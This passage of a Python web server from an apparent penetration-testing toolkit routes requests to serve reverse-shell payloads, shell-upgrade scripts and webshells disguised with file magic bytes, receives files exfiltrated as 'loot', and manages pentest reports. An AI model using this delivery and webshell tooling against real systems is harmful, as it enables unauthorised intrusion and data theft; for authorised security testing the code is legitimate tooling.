        var dot=active?'<span style="color:var(--green)">●</span>':'<span style="color:var(--text2)">○</span>';
        var info=active?'porta '+s.port+' — '+s.events+' eventi':'inattivo';
        h+='<div style="background:var(--surface);border:1px solid var(--border);border-radius:6px;padding:10px 14px">'
          +dot+' <strong style="color:'+colors[t]+'">'+t.toUpperCase()+'</strong>'
          +'<div style="color:var(--text2);font-size:12px;margin-top:3px">'+info+'</div></div>';
      });
      statusDiv.innerHTML=h;
    }).catch(function(){});
  }

  function pollLogs(){
    var url='/api/catch/logs?since='+offset;
    var f=filterEl.value;
    if(f)url+='&type='+f;
    fetch(url).then(function(r){return r.json();}).then(function(data){
      statusTxt.textContent='live';
      statusTxt.style.color='var(--green)';
      if(data.entries&&data.entries.length){
        data.entries.forEach(function(e){
          var tr=document.createElement('tr');
          var c=colors[e.type]||'var(--text2)';
          tr.innerHTML='<td class="log-ts">'+esc(e.ts)+'</td>'
            +'<td style="color:'+c+';font-weight:600;font-size:12px">'+esc((e.type||'').toUpperCase())+'</td>'
            +'<td class="log-client">'+esc(e.client)+'</td>'
            +'<td class="log-msg">'+esc(e.msg)+'</td>';
          tbody.appendChild(tr);
        });
        offset=data.total;
        if(autoChk.checked){
          var wrap=document.querySelector('.log-table-wrap');
          wrap.scrollTop=wrap.scrollHeight;
        }
      }
    }).catch(function(){
      statusTxt.textContent='disconnected';
      statusTxt.style.color='var(--red)';
    });
  }

  function esc(s){var d=document.createElement('div');d.textContent=s;return d.innerHTML;}
  pollStatus();pollLogs();
  setInterval(function(){pollStatus();pollLogs();},2000);
})();
</script>"""
    return _base_html("Catch", body, active="catch")


def _page_logs() -> str:
    body = """\
<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Logs</div>
<div class="page-title">Server Logs</div>
<div class="page-sub" id="log-count">0 entries</div>
<div style="margin:12px 0;display:flex;gap:10px;align-items:center;flex-wrap:wrap">
  <label style="display:flex;align-items:center;gap:6px;color:var(--text2);font-size:13px;cursor:pointer">
    <input type="checkbox" id="log-auto" checked> Auto-scroll
  </label>
  <button onclick="document.getElementById('log-body').innerHTML='';window._logReset()"
    style="background:var(--surface);border:1px solid var(--border);color:var(--text2);
    padding:4px 12px;border-radius:4px;cursor:pointer;font-size:12px">Clear</button>
  <span style="color:var(--text2);font-size:11px;margin-left:auto" id="log-status">connecting...</span>
</div>
<div class="log-table-wrap">
<table class="log-table">
<thead><tr><th style="width:70px">Ora</th><th style="width:130px">Client</th><th>Request</th></tr></thead>
<tbody id="log-body"></tbody>
</table>
</div>
</div>
<script>
(function(){
  var offset=0;
  var tbody=document.getElementById('log-body');
  var countEl=document.getElementById('log-count');
  var statusEl=document.getElementById('log-status');
  var autoChk=document.getElementById('log-auto');
  window._logReset=function(){fetch('/api/logs?since=0').then(function(r){return r.json();}).then(function(d){offset=d.total;});};

  function poll(){
    fetch('/api/logs?since='+offset)
    .then(function(r){return r.json();})
    .then(function(data){
      statusEl.textContent='live';
      statusEl.style.color='var(--green)';
      if(data.entries&&data.entries.length){
        data.entries.forEach(function(e){
          var tr=document.createElement('tr');
          tr.innerHTML='<td class="log-ts">'+esc(e.ts)+'</td>'+
            '<td class="log-client">'+esc(e.client)+'</td>'+
            '<td class="log-msg">'+esc(e.msg)+'</td>';
          tbody.appendChild(tr);
        });
        offset=data.total;
        var shown=tbody.children.length;
        countEl.textContent=shown+' entr'+(shown===1?'y':'ies');
        if(autoChk.checked){
          var wrap=document.querySelector('.log-table-wrap');
          wrap.scrollTop=wrap.scrollHeight;
        }
      }
    })
    .catch(function(){
      statusEl.textContent='disconnected';
      statusEl.style.color='var(--red)';
    });
  }
  function esc(s){var d=document.createElement('div');d.textContent=s;return d.innerHTML;}
  poll();
  setInterval(poll,2000);
})();
</script>"""
    return _base_html("Logs", body, active="logs")


def _page_search_results(query: str) -> str:
    results = _search_all(query)
    eq = html.escape(query)
    cat_labels = {"notes": "Notes", "vuln": "Vuln", "tools": "Tools"}

    def _hl_html(text: str) -> str:
        escaped = html.escape(text)
        import re as _re
        return _re.sub(
            f"({_re.escape(eq)})",
            r"<mark>\1</mark>",
            escaped,
            flags=_re.IGNORECASE,
        )

    cards = ""
    for r in results:
        tag_cls = r["section"]
        tag_label = cat_labels.get(r["section"], r["section"])
        href = f"{r['href']}?q={html.escape(query)}"
        cards += f"""<a href="{href}" style="text-decoration:none"><div class="search-page-item">
<div class="sp-header"><span class="sp-tag {tag_cls}">{tag_label}</span>
<span class="sp-name">{_hl_html(r['name'])}</span></div>
<div class="sp-ctx">{_hl_html(r['context'])}</div>
</div></a>\n"""

    if not results:
        cards = f'<p style="color:var(--text2);text-align:center;padding:40px 0">Nessun risultato per "{eq}"</p>'

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Ricerca</div>
<div class="page-title">Ricerca: {eq}</div>
<div class="page-sub">{len(results)} risultat{'o' if len(results) == 1 else 'i'}</div>
{cards}
</div>"""
    return _base_html(f"Ricerca: {query}", body)


def get_web_url() -> str | None:
    if _server is None:
        return None
    port = _server.server_address[1]
    return f"http://{_lhost}:{port}"


def _parse_multipart_file(body: bytes, content_type: str) -> tuple[str, bytes] | None:
    """Nome e contenuto del primo campo "file" di un form multipart, o None."""
    return next(_multipart_files(body, content_type), None)


def _multipart_files(body: bytes, content_type: str):
    """Genera (nome, contenuto) per ogni campo "file" di un form multipart.

    Sostituisce il modulo cgi, rimosso da Python 3.13.
    """
    match = re.search(r'boundary=(?:"([^"]+)"|([^;\s]+))', content_type, re.I)
    if not match:
        return
    delimiter = b"\r\n--" + (match.group(1) or match.group(2)).encode("latin-1", "replace")
    # Il primo delimitatore non è preceduto da CRLF: lo si aggiunge.
    for part in (b"\r\n" + body).split(delimiter)[1:]:
        if part.startswith(b"--"):
            break
        head, separator, data = part.partition(b"\r\n\r\n")
        if not separator:
            continue
        head_text = head.decode("utf-8", errors="replace")
        name = re.search(r'[;\s]name="([^"]*)"', head_text, re.I)
        filename = re.search(r'filename="((?:\\.|[^"\\])*)"', head_text, re.I)
        if name and name.group(1) == "file" and filename and filename.group(1):
            clean = re.sub(r'\\(["\\])', r"\1", filename.group(1))
            yield clean.replace("%22", '"'), data


def _content_disposition(kind: str, name: str) -> str:
    """Header valido anche per nomi con virgolette, a capo o non latin-1."""
    ascii_name = re.sub(r'[^\x20-\x7e]|["\\]', "_", name)
    return f"{kind}; filename=\"{ascii_name}\"; filename*=UTF-8''{quote(name, safe='')}"


def _int_param(qs: dict, key: str) -> int:
    value = qs.get(key, ["0"])[0]
    return int(value) if re.fullmatch(r"[0-9]{1,15}", value) else 0


def _entries_since(entries: list[dict], since: int) -> tuple[list[dict], int]:
    """Voci con numero > since e ultimo numero assegnato.

    Il numero non riparte quando le voci vecchie vengono scartate; se il client
    ne ha uno più alto, il server è stato riavviato e si riparte da capo.
    """
    last = entries[-1]["n"] if entries else since
    if since > last:
        since = 0
    return [e for e in entries if e["n"] > since], last


class SlRequestHandler(http.server.BaseHTTPRequestHandler):

    def log_message(self, fmt, *args):
        import time as _time
        msg = fmt % args
        if "/api/logs" in msg or "/api/recon/" in msg:
            return
        client = self.client_address[0]
        ts = _time.strftime("%H:%M:%S")
        with _log_lock:
            entry = {"n": next(_entry_numbers), "ts": ts, "client": client, "msg": msg}
            _log_entries.append(entry)
            if len(_log_entries) > _LOG_MAX:
                del _log_entries[: len(_log_entries) - _LOG_MAX]

    def _send_text(self, body: str, content_type: str = "text/plain") -> None:
        data = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _send_html(self, body: str) -> None:
        self._send_text(body, content_type="text/html; charset=utf-8")

    def _payload_vars(self) -> dict[str, str | int]:
        return {"lhost": _lhost, "lport": _lport}

    def do_GET(self) -> None:
        from urllib.parse import urlparse, parse_qs
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        qs = parse_qs(parsed.query)
        pv = self._payload_vars()

        ua = self.headers.get("User-Agent", "")
        is_curl = "curl" in ua.lower()

        if path == "/":
            if is_curl:
                self._serve_index(pv)
            else:
                self._send_html(_page_home())
        elif path in ("/upgrade", "/upgrade_revshell"):
            self._send_text(UPGRADE_TEMPLATE.format(**pv))
        elif path == "/upgrade2":
            self._send_text(UPGRADE2_TEMPLATE)
        elif path == "/rev":
            self._send_text(REVSHELL_BASH.format(**pv))
        elif path == "/revps":
            self._send_text(REVSHELL_PS.format(**pv))
        elif path == "/sh":
            self._send_text(REVSHELL_PYTHON.format(**pv))
        elif path == "/api/webshell":
            self._serve_webshell(qs)
        elif path == "/linseal":
            self._serve_linseal(qs)
        elif path == "/winseal":
            self._serve_winseal(qs)
        elif path == "/slrecon":
            self._serve_slrecon(qs)
        elif path == "/api/search":
            q = qs.get("q", [""])[0]
            results = _search_all(q)
            self._send_json({"results": results})
        elif path == "/search":
            q = qs.get("q", [""])[0]
            self._send_html(_page_search_results(q))
        elif path == "/logs":
            self._send_html(_page_logs())
        elif path == "/api/logs":
            with _log_lock:
                entries, total = _entries_since(_log_entries, _int_param(qs, "since"))
            self._send_json({"entries": entries, "total": total})
        elif path == "/catch":
            self._send_html(_page_catch())
        elif path == "/api/catch/logs":
            stype = qs.get("type", [None])[0]
            entries, total = _entries_since(catch_logs(stype), _int_param(qs, "since"))
            self._send_json({"entries": entries, "total": total})
        elif path == "/api/catch/status":
            info = {}
            for st in _CATCH_TYPES:
                if st in _catch_servers:
                    si = _catch_servers[st]
                    info[st] = {"active": True, "port": si["port"],
                                "events": len(si["logs"])}
                else:
                    info[st] = {"active": False}
            self._send_json(info)
        elif path == "/notes":
            self._send_html(_page_list("Notes", "notes", _discover_notes()))
        elif path.startswith("/notes/"):
            sub = path[7:].strip("/")
            if sub and "/" not in sub and (NOTES_ROOT / sub).is_dir():
                sub_items = [(k, n) for k, n in _discover_notes() if k.startswith(sub + "/")]
                label = sub.replace("-", " ").capitalize()
                self._send_html(_page_list(f"Notes — {label}", "notes", sub_items, group_subfolders=False))
            elif sub and "/" not in sub and (folder := next(
                    (d.name for d in NOTES_ROOT.iterdir()
                     if d.is_dir() and d.name.lower() == sub.lower()), None)):
                self.send_response(302)
                self.send_header("Location", f"/notes/{quote(folder)}/")
                self.send_header("Content-Length", "0")
                self.end_headers()
            else:
                self._serve_md_page("notes", "Notes", NOTES_ROOT, path[7:])
        elif path == "/vuln":
            self._send_html(_page_list("Vuln", "vuln", _discover_vulns()))
        elif path.startswith("/vuln/"):
            self._serve_md_page("vuln", "Vuln", VULN_ROOT, path[6:])
        elif path == "/tools":
            self._send_html(_page_list("Tools", "tools", _discover_tools()))
        elif path.startswith("/tools/"):
            self._serve_tool_page(path[7:])
        elif path == "/static":
            self._send_html(_page_static_list())
        elif path.startswith("/static/edit/"):
            name = unquote(path[13:])
            if ".." in name or "/" in name:
                self.send_error(403)
            else:
                self._send_html(_page_static_edit(name))
        elif path.startswith("/assets/"):
            name = path[8:]
            if ".." in name.split("/"):
                self.send_error(403)
            else:
                self._serve_asset(name)
        elif path.startswith("/static/"):
            name = unquote(path[8:])
            if ".." in name or "/" in name:
                self.send_error(403)
            else:
                fpath = STATIC_ROOT / name
                if fpath.is_file():
                    self._serve_static(name)
                else:
                    self._send_html(_page_static_list())
        elif path == "/delivery":
            ua = self.headers.get("User-Agent", "")
            if "curl" in ua.lower():
                self._serve_index(pv)
            else:
                self._send_html(_page_delivery())
        elif path == "/loot":
            self._send_html(_page_loot())
        elif path == "/bloodhound":
            from lib.bloodhound import list_collections
            from lib.bloodhound_web import page_list
            self._send_html(_base_html("BloodHound", page_list(list_collections()), active="bloodhound"))
        elif path.startswith("/bloodhound/"):
            self._serve_bloodhound(path[12:])
        elif path.startswith("/api/bloodhound/"):
            self._api_bloodhound(path[16:], qs)
        elif path == "/recon":
            self._serve_recon_list(qs.get("q", [""])[0].strip())
        elif path.startswith("/recon/"):
            self._serve_recon(path[7:], parsed.query)
        elif path.startswith("/api/recon/"):
            self._api_recon(path[11:], qs)
        elif path == "/subnettools":
            self._send_html(_page_subnettools())
        elif path == "/subnettools/raw":
            self._send_html(_subnettools_raw())
        elif path == "/pet":
            self._send_html(_page_pet())
        elif path in {"/pet/minigame", "/minigame"}:
            self._send_html(_page_minigame())
        elif path == "/burp":
            self._send_html(_page_burp())
        elif path == "/report":
            self._send_html(_page_report())
        elif path.startswith("/report/wizard/"):
            slug = path[15:]
            if ".." in slug or "/" in slug:
                self.send_error(403)
            else:
                self._send_html(_page_report_wizard(slug))
        elif path == "/api/report/data":
            self._api_report_data(qs.get("slug", [""])[0])
        elif path.startswith("/report/html/"):
            self._serve_report_html(path[13:])
        elif path == "/report/template-html":
            self._serve_report_template_html()
        elif path == "/api/report/msf-search":
            self._api_report_msf_search(qs.get("q", [""])[0])
        elif path == "/api/report/lib-search":
            self._api_report_lib_search(qs.get("q", [""])[0])
        elif path.startswith("/report/img/"):
            rest = path[12:]
            parts = rest.split("/", 1)
            if len(parts) != 2 or ".." in rest:
                self.send_error(403)
            else:
                self._serve_report_image(parts[0], parts[1])
        elif path.startswith("/report-assets/"):
            self._serve_report_asset_file(path[15:])
        elif path.startswith("/report/assets/"):
            self._serve_report_asset_file(path[15:])
        elif path.startswith("/reports/"):
            self._serve_reports_file(path)
        elif path.startswith("/report/view/"):
            slug = path[13:]
            if ".." in slug or "/" in slug:
                self.send_error(403)
            else:
                self._send_html(_page_report_view(slug))
        elif path.startswith("/report/raw/"):
            self._serve_report_raw(path[12:])
        elif path.startswith("/report/pdf/"):
            self._serve_report_pdf(path[12:])
        elif path.startswith("/loot/view/"):
            name = unquote(path[11:])
            if ".." in name or "/" in name:
                self.send_error(403)
            else:
                self._send_html(_page_loot_view(name))
        elif path.startswith("/loot/raw/"):
            self._serve_loot_raw(unquote(path[10:]))
        else:
            self._serve_static(unquote(path))

    def _serve_md_page(self, section: str, label: str, root: Path, name: str) -> None:
        if ".." in name.split("/"):
            self.send_error(403)
            return
        md_file = root / f"{name}.md"
        try:
            if not md_file.resolve().is_relative_to(root.resolve()):
                self.send_error(403)
                return
        except (OSError, ValueError):
            self.send_error(403)
            return
        if not md_file.is_file():
            found = _find_md(root, name)
            if found:
                self.send_response(302)
                self.send_header("Location", f"/{section}/{quote(found)}/")
                self.send_header("Content-Length", "0")
                self.end_headers()
            else:
                self.send_error(404, "Pagina non trovata")
            return
        md_text = md_file.read_text(encoding="utf-8", errors="replace")
        self._send_html(_page_md(section, label, name, md_text))

    def _serve_tool_page(self, name: str) -> None:
        if ".." in name or "/" in name:
            self.send_error(403)
            return
        tool_dir = TOOL_ROOT / name
        if not tool_dir.is_dir():
            self.send_error(404, f"Tool non trovato: {name}")
            return
        help_f = tool_dir / "help.md"
        if not help_f.exists():
            help_f = tool_dir / "help.txt"
        if not help_f.exists():
            self.send_error(404, f"Nessun help per: {name}")
            return
        md_text = help_f.read_text(encoding="utf-8", errors="replace")
        self._send_html(_page_md("tools", "Tools", name, md_text))

    def _serve_index(self, pv: dict) -> None:
        files = []
        if STATIC_ROOT.is_dir():
            for f in sorted(STATIC_ROOT.iterdir()):
                if f.is_file() and not f.name.startswith("."):
                    size = f.stat().st_size
                    if size > 1_048_576:
                        label = f"{size / 1_048_576:.1f} MB"
                    elif size > 1024:
                        label = f"{size / 1024:.1f} KB"
                    else:
                        label = f"{size} B"
                    base = f"http://{_lhost}:{self.server.server_address[1]}"
                    files.append(
                        f'  <li><a href="/{f.name}"><code>{f.name}</code></a> ({label})'
                        f" — <code>curl {base}/{f.name} -o {f.name}</code></li>"
                    )
        file_list = "\n".join(files) if files else "  <li><em>Nessun file in static/</em></li>"
        base = f"http://{_lhost}:{self.server.server_address[1]}"
        html = INDEX_TEMPLATE.format(base=base, file_list=file_list, **pv)
        self._send_text(html, content_type="text/html")

    def _serve_webshell(self, qs: dict) -> None:
        wtype = qs.get("type", ["php"])[0].lower()
        fmt = qs.get("fmt", ["none"])[0].lower()
        entry = WEBSHELL_TEMPLATES.get(wtype)
        fentry = WEBSHELL_FORMATS.get(fmt)
        if entry is None or fentry is None:
            self._send_json({"ok": False, "error": "Tipo o formato non valido"}, status=400)
            return
        body = entry["template"].format(lhost=_lhost or "LHOST", lport=_lport).encode("utf-8")
        data = fentry["magic"] + body
        fname = f"sealion.{entry['ext']}{fentry['suffix']}"
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", _content_disposition("attachment", fname))
        self.end_headers()
        self.wfile.write(data)

    def _serve_asset(self, name: str) -> None:
        """Serve un file da assets/ (icone UI) con il MIME corretto."""
        import mimetypes
        target = PROJECT_ROOT / "assets" / name
        if not target.is_file():
            self.send_error(404)
            return
        try:
            data = target.read_bytes()
        except OSError:
            self.send_error(500)
            return
        ctype = mimetypes.guess_type(name)[0] or "application/octet-stream"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_static(self, path: str) -> None:
        name = path.lstrip("/")
        if ".." in name or "\0" in name:
            self.send_error(403)
            return
        target = STATIC_ROOT / name
        if not target.is_file():
            self.send_error(404, "File non trovato")
            return
        try:
            data = target.read_bytes()
        except OSError:
            self.send_error(500)
            return
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", _content_disposition("attachment", target.name))
        self.end_headers()
        self.wfile.write(data)

    def _send_json(self, obj: dict, status: int = 200) -> None:
        data = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _read_body(self) -> bytes:
        length = int(self.headers.get("Content-Length", 0))
        return self.rfile.read(length)

    def _safe_static_name(self, name: str) -> Path | None:
        if not name or ".." in name or "/" in name or "\\" in name or name.startswith("."):
            return None
        return STATIC_ROOT / name

    def do_POST(self) -> None:
        path = self.path.split("?")[0].rstrip("/")

        if path == "/api/static/save":
            self._api_save()
        elif path == "/api/static/delete":
            self._api_delete()
        elif path == "/api/static/upload":
            self._api_upload()
        elif path == "/upload" or path.startswith("/upload/"):
            self._api_loot_upload(path)
        elif path == "/api/loot/delete":
            self._api_loot_delete()
        elif path == "/api/loot/clear":
            self._api_loot_clear()
        elif path == "/api/lport":
            self._api_lport()
        elif path == "/api/burp/generate":
            self._api_burp_generate()
        elif path == "/api/burp/estimate":
            self._api_burp_estimate()
        elif path == "/api/bloodhound/upload":
            self._api_bloodhound_upload()
        elif path == "/api/bloodhound/delete":
            self._api_bloodhound_delete()
        elif path == "/api/recon/delete":
            self._api_recon_delete()
        elif path == "/api/report/new":
            self._api_report_new()
        elif path == "/api/report/build":
            self._api_report_build()
        elif path == "/api/report/delete":
            self._api_report_delete()
        elif path == "/api/report/meta":
            self._api_report_meta()
        elif path == "/api/report/finding":
            self._api_report_finding()
        elif path == "/api/report/finding/delete":
            self._api_report_finding_delete()
        elif path == "/api/report/section":
            self._api_report_section()
        elif path == "/api/report/asset":
            self._api_report_asset()
        elif path == "/api/report/preview":
            self._api_report_preview()
        elif path == "/api/report/section_md":
            self._api_report_section_md()
        elif path == "/api/report/preview_html":
            self._api_report_preview_html()
        elif path == "/api/report/raw":
            self._api_report_raw()
        else:
            self.send_error(404)

    def do_PUT(self) -> None:
        path = self.path.split("?")[0].rstrip("/")
        if path.startswith("/upload/"):
            self._api_loot_upload(path)
        else:
            self.send_error(404)

    def _api_save(self) -> None:
        try:
            body = json.loads(self._read_body())
            name = body.get("name", "").strip()
            content = body.get("content", "")
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, 400)
            return
        target = self._safe_static_name(name)
        if target is None:
            self._send_json({"ok": False, "error": "Nome file non valido"}, 400)
            return
        STATIC_ROOT.mkdir(parents=True, exist_ok=True)
        try:
            target.write_text(content, encoding="utf-8")
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, 500)
            return
        self._send_json({"ok": True, "name": name})

    def _api_delete(self) -> None:
        try:
            body = json.loads(self._read_body())
            name = body.get("name", "").strip()
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, 400)
            return
        target = self._safe_static_name(name)
        if target is None or not target.is_file():
            self._send_json({"ok": False, "error": "File non trovato"}, 404)
            return
        try:
            target.unlink()
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, 500)
            return
        self._send_json({"ok": True})

    def _api_upload(self) -> None:
        content_type = self.headers.get("Content-Type", "")
        if "multipart/form-data" not in content_type:
            self._send_json({"ok": False, "error": "Richiesto multipart/form-data"}, 400)
            return
        received = _parse_multipart_file(self._read_body(), content_type)
        if received is None:
            self._send_json({"ok": False, "error": "Nessun file ricevuto"}, 400)
            return
        filename, data = received
        name = Path(filename).name
        target = self._safe_static_name(name)
        if target is None:
            self._send_json({"ok": False, "error": "Nome file non valido"}, 400)
            return
        STATIC_ROOT.mkdir(parents=True, exist_ok=True)
        try:
            target.write_bytes(data)
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, 500)
            return
        self._send_json({"ok": True, "name": name})

    def _api_loot_upload(self, path: str) -> None:
        client_ip = self.client_address[0]
        content_type = self.headers.get("Content-Type", "")

        filename_from_path = ""
        if path.startswith("/upload/"):
            filename_from_path = unquote(path[8:])
            if ".." in filename_from_path or "/" in filename_from_path:
                self._send_json({"ok": False, "error": "Nome file non valido"}, 400)
                return

        if "multipart/form-data" in content_type:
            received = _parse_multipart_file(self._read_body(), content_type)
            if received is None:
                self._send_json({"ok": False, "error": "Nessun file ricevuto"}, 400)
                return
            filename, data = received
            filename = filename_from_path or Path(filename).name
        else:
            data = self._read_body()
            if not data:
                self._send_json({"ok": False, "error": "Body vuoto"}, 400)
                return
            filename = filename_from_path or "upload"

        saved = _save_loot_file(data, filename, client_ip)
        size = len(data)
        if size > 1_048_576:
            label = f"{size / 1_048_576:.1f} MB"
        elif size > 1024:
            label = f"{size / 1024:.1f} KB"
        else:
            label = f"{size} B"
        self._send_json({"ok": True, "name": saved, "size": label})

    def _api_loot_delete(self) -> None:
        try:
            body = json.loads(self._read_body())
            name = body.get("name", "").strip()
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, 400)
            return
        if not name or ".." in name or "/" in name or "\\" in name:
            self._send_json({"ok": False, "error": "Nome non valido"}, 400)
            return
        target = LOOT_ROOT / name
        if not target.is_file():
            self._send_json({"ok": False, "error": "File non trovato"}, 404)
            return
        try:
            target.unlink()
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, 500)
            return
        self._send_json({"ok": True})

    def _api_loot_clear(self) -> None:
        if not LOOT_ROOT.is_dir():
            self._send_json({"ok": True, "deleted": 0})
            return
        count = 0
        for f in LOOT_ROOT.iterdir():
            if f.is_file() and not f.name.startswith("."):
                f.unlink()
                count += 1
        self._send_json({"ok": True, "deleted": count})

    def _api_lport(self) -> None:
        try:
            body = json.loads(self._read_body())
            port = int(body.get("port", 0))
        except (json.JSONDecodeError, ValueError, TypeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        msg = set_lport(port)
        if "non valida" in msg:
            self._send_json({"ok": False, "error": msg}, status=400)
        else:
            self._send_json({"ok": True, "lport": _lport})

    def _api_burp_generate(self) -> None:
        try:
            body = json.loads(self._read_body())
            profile_data = body.get("profile", {})
            level = body.get("level", "medium")
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        if level not in ("fast", "medium", "full"):
            level = "medium"
        try:
            from lib.burp import generate_from_dict
            passwords = generate_from_dict(profile_data, level)
            self._send_json({"ok": True, "passwords": passwords, "count": len(passwords)})
        except Exception as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)

    def _api_burp_estimate(self) -> None:
        try:
            body = json.loads(self._read_body())
            profile_data = body.get("profile", {})
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        try:
            from lib.burp import estimate_counts
            counts = estimate_counts(profile_data)
            self._send_json({"ok": True, "counts": counts})
        except Exception as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)

    # ------------------------------------------------------------------
    # Report API + file serving
    # ------------------------------------------------------------------

    def _api_report_new(self) -> None:
        try:
            body = json.loads(self._read_body())
            client = str(body.get("client", "")).strip()
            rtype = str(body.get("rtype", "")).strip() or "Penetration Test Interno"
            box = str(body.get("box", "black")).strip()
            domain = str(body.get("domain", "")).strip()
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        if not client:
            self._send_json({"ok": False, "error": "Nome cliente mancante"}, status=400)
            return
        try:
            from lib.report import create_report
            out = create_report(client, rtype, box=box, domain=domain)
            self._send_json({"ok": True, "slug": out.parent.name, "path": str(out)})
        except (ValueError, FileExistsError, FileNotFoundError) as e:
            self._send_json({"ok": False, "error": str(e)}, status=400)
        except Exception as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)

    def _api_report_build(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import build_report
        ok, msg = build_report(slug)
        if ok:
            self._send_json({"ok": True, "pdf": msg})
        else:
            self._send_json({"ok": False, "error": msg}, status=400)

    def _api_report_delete(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        try:
            shutil.rmtree(Path(rep["md"]).parent)
            self._send_json({"ok": True})
        except OSError as e:
            self._send_json({"ok": False, "error": str(e)}, status=500)

    def _api_report_data(self, slug: str) -> None:
        from lib.report import find_report, load_meta, get_sections
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        meta = load_meta(rep["slug"])
        if meta is None:
            self._send_json({"ok": False, "error": "meta.json mancante — report in vecchio formato"}, status=400)
            return
        md_text = Path(rep["md"]).read_text(encoding="utf-8", errors="replace")
        sections = {k: re.sub(r"<!--.*?-->", "", v, flags=re.S).strip()
                    for k, v in get_sections(md_text).items()}
        self._send_json({"ok": True, "slug": rep["slug"], "meta": meta,
                         "sections": sections, "raw": md_text,
                         "pdf": bool(rep["pdf"])})

    def _api_report_meta(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            meta = body.get("meta", {})
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, load_meta, save_meta, sync_report
        rep = find_report(slug)
        if rep is None or not isinstance(meta, dict):
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        old = load_meta(rep["slug"]) or {}
        for key in ("client", "rtype", "box", "domain", "date_start", "date_end",
                    "time_start", "time_end", "scope", "style",
                    "contacts", "versions", "methodology", "risk_override",
                    "compromised_hosts", "compromised_users", "credentials",
                    "cleanup"):
            if key in meta:
                old[key] = meta[key]
        if not str(old.get("client", "")).strip():
            self._send_json({"ok": False, "error": "Nome cliente obbligatorio"}, status=400)
            return
        save_meta(rep["slug"], old)
        ok, msg = sync_report(rep["slug"])
        self._send_json({"ok": ok, "error": None if ok else msg})

    def _api_report_finding(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            index = body.get("index")
            finding = body.get("finding", {})
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        if not isinstance(finding, dict) or not str(finding.get("title", "")).strip():
            self._send_json({"ok": False, "error": "Titolo del finding obbligatorio"}, status=400)
            return
        from lib.report import find_report, add_finding
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        idx = int(index) if isinstance(index, int) else None
        ok, msg = add_finding(rep["slug"], finding, idx)
        self._send_json({"ok": ok, "message": msg, "error": None if ok else msg},
                        status=200 if ok else 400)

    def _api_report_finding_delete(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            index = int(body.get("index", -1))
        except (json.JSONDecodeError, UnicodeDecodeError, ValueError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, delete_finding
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        ok, msg = delete_finding(rep["slug"], index)
        self._send_json({"ok": ok, "error": None if ok else msg}, status=200 if ok else 400)

    def _api_report_section(self) -> None:
        try:
            body = json.loads(self._read_body())
            slug = str(body.get("slug", "")).strip()
            section = str(body.get("section", "")).strip()
            content = str(body.get("content", ""))
        except (json.JSONDecodeError, UnicodeDecodeError):
            self._send_json({"ok": False, "error": "JSON non valido"}, status=400)
            return
        from lib.report import find_report, update_section
        rep = find_report(slug)
        if rep is None:
            self._send_json({"ok": False, "error": "Report non trovato"}, status=404)
            return
        ok = update_section(rep["slug"], section, content)
        self._send_json({"ok": ok, "error": None if ok else "Sezione non trovata nel .md"},
                        status=200 if ok else 400)

    def _api_report_msf_search(self, q: str) -> None:
